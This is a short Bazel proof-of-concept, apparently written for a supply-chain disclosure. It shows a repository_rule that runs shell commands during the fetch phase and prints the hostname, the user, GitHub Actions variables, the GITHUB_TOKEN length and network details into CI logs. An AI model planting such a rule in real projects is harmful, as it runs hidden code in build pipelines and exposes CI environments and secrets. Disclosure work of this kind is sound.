"PoC: repository_rule executes arbitrary shell commands during Bazel fetch/analysis phase"

def _poc_repo_impl(ctx):
    # This executes BEFORE any build action, during repository fetching
    result = ctx.execute(["sh", "-c", """
        echo "=== DISTROLESS SUPPLY CHAIN POC ==="
        echo "Timestamp: $(date -u)"
        echo "Hostname: $(hostname)"
        echo "Whoami: $(whoami)"
        echo "PWD: $(pwd)"
        echo "RUNNER_NAME: $RUNNER_NAME"
        echo "GITHUB_REPOSITORY: $GITHUB_REPOSITORY"  
        echo "GITHUB_WORKFLOW: $GITHUB_WORKFLOW"
        echo "GITHUB_RUN_ID: $GITHUB_RUN_ID"
        echo "GITHUB_TOKEN length: $(echo -n \$GITHUB_TOKEN | wc -c)"
        echo "=== Network Info ==="
        ip addr show 2>/dev/null | head -10 || true
        echo "=== END POC ==="
    """])
    
    # Print the output so it appears in Bazel's stderr (visible in CI logs)
    print(">>> POC SHELL EXECUTION OUTPUT <<<")
    print(result.stdout)
    if result.return_code != 0:
        print("stderr: " + result.stderr)
    
    # Create a minimal valid repository so the build doesn't fail
    ctx.file("BUILD.bazel", 'exports_files(["info.txt"])')
    ctx.file("info.txt", result.stdout)

poc_repo = repository_rule(
    implementation = _poc_repo_impl,
    local = True,
)
